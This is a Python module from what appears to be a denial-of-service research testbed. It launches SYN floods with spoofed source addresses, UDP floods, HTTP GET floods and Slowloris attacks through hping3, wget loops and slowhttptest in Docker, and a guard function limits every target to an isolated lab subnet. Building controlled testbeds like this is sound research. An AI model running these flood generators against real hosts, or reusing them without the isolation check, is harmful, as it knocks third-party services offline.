"""Attack launchers for the testbed. Each returns a running container (or list) that is stopped
by the orchestrator at the end of the attack window.

Hard safety rule (PROJECT_BRIEF Sec. 4): every target must be inside 172.30.0.0/24. assert_target()
is called before any generator starts; the orchestrator also re-checks isolation before each batch.

Attack classes (map to Table T1):
  syn      SYN flood (protocol)          hping3 -S --flood           -> backlog / connection table
  udp      UDP flood  (volumetric)       hping3 --udp --flood        -> link bandwidth (capped veth)
  http     HTTP GET flood (application)  many concurrent GET workers -> app workers, DB
  slow     Slowloris-style (application) slowhttptest -H             -> connection slots

Intensity is a dict of knobs per class, set by calibration (experiments/intensity.yaml).
All generators attach only to tb_edge and are pinned to cores 10-15 (target app uses 2-7).
"""
import ipaddress
import subprocess

GEN_CPUS = "10-15"
NET = "tb_edge"
TESTBED_NET = ipaddress.ip_network("172.30.0.0/24")


def assert_target(ip):
    if ipaddress.ip_address(ip) not in TESTBED_NET:
        raise SystemExit(f"REFUSED: target {ip} is outside the testbed network {TESTBED_NET}")


def _run(name, image, cmd, cap_net_admin=False):
    args = ["docker", "run", "-d", "--rm", "--name", name, "--network", NET,
            "--cpuset-cpus", GEN_CPUS]
    if cap_net_admin:
        args += ["--cap-add", "NET_ADMIN", "--cap-add", "NET_RAW"]
    args += image + cmd
    cid = subprocess.run(args, capture_output=True, text=True, check=True).stdout.strip()
    return cid


# Ghost source IPs: addresses inside the testbed subnet that no container owns. Spoofing the SYN
# source to these makes the target's SYN-ACKs go onto the bridge unanswered, so half-open entries
# persist and the backlog fills. (On the isolated bridge the target has no default route, so
# off-subnet spoofed sources would make SYN-ACKs unroutable and no state would form; the
# backlog-exhaustion mechanism is identical to an Internet-facing server. Noted in the paper.)
def ghost_sources(n):
    return [f"172.30.0.{200 + i}" for i in range(min(n, 50))]


def start(attack, target_ip, port, intensity, idx=0):
    """Launch an attack. Returns a list of container names (stop with `docker stop`)."""
    assert_target(target_ip)
    subprocess.run(["docker", "rm", "-f"] + [f"tb-atk-{attack}-{idx}-{k}" for k in range(60)],
                   capture_output=True)

    def nm(k=0):
        return f"tb-atk-{attack}-{idx}-{k}"

    if attack == "syn":
        # one hping3 per ghost source; more sources -> more half-open connections (intensity knob)
        rate = intensity.get("rate")  # inter-packet gap in microseconds, or None for --flood
        names = []
        for k, src in enumerate(ghost_sources(int(intensity.get("sources", 8)))):
            cmd = ["hping3", "-S", "-p", str(port), "-a", src, target_ip]
            cmd[4:4] = ["--flood"] if rate is None else ["-i", f"u{rate}"]
            names.append(_run(nm(k), ["tb-attack:1"], cmd, cap_net_admin=True))
        return names
    if attack == "udp":
        sz = str(intensity.get("size", 1200))
        rate = intensity.get("rate")
        names = []
        for k in range(int(intensity.get("streams", 1))):
            # real source (a volumetric flood needs bandwidth, not spoofing): one hping3 sends
            # ~2 Gbit/s, so a few streams saturate the 100 Mbit link cap and legit packets drop.
            cmd = ["hping3", "--udp", "-p", str(port), "-d", sz, target_ip]
            cmd[4:4] = ["--flood"] if rate is None else ["-i", f"u{rate}"]
            names.append(_run(nm(k), ["tb-attack:1"], cmd, cap_net_admin=True))
        return names
    if attack == "http":
        conc = int(intensity.get("concurrency", 50))
        path = intensity.get("path", "/")
        url = f"http://{target_ip}:{port}{path}"
        # GET flood: `conc` parallel infinite wget loops (ab/wrk-equivalent for a plain GET flood)
        script = (f"for i in $(seq 1 {conc}); do (while true; do "
                  f"wget -q -O /dev/null -T 5 '{url}' 2>/dev/null; done) & done; wait")
        return [_run(nm(), ["alpine:3.20", "sh", "-c"], [script])]
    if attack == "slow":
        conc = int(intensity.get("connections", 500))
        rate = int(intensity.get("rate_hz", 10))
        url = f"http://{target_ip}:{port}/"
        # slowhttptest in SlowLoris mode: open `conc` partial requests and trickle headers
        cmd = ["slowhttptest", "-c", str(conc), "-H", "-i", "10", "-r", str(rate),
               "-t", "GET", "-u", url, "-x", "24", "-p", "3", "-l", "100000"]
        return [_run(nm(), ["tb-attack:1"], cmd)]
    raise SystemExit(f"unknown attack {attack}")
